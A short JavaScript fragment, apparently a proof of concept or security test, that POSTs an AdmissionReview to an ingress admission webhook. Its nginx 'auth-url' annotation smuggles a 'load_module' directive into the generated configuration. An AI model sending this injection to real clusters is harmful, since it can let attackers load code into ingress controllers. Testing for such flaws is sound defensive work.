const body = JSON.stringify({kind: "AdmissionReview", request: {object: {metadata: {annotations: {
"nginx.ingress.kubernetes.io/auth-url": "http://example.invalid#;load_module test;\n"
}}}}});
fetch(base + "/admission", {method: "POST", body});
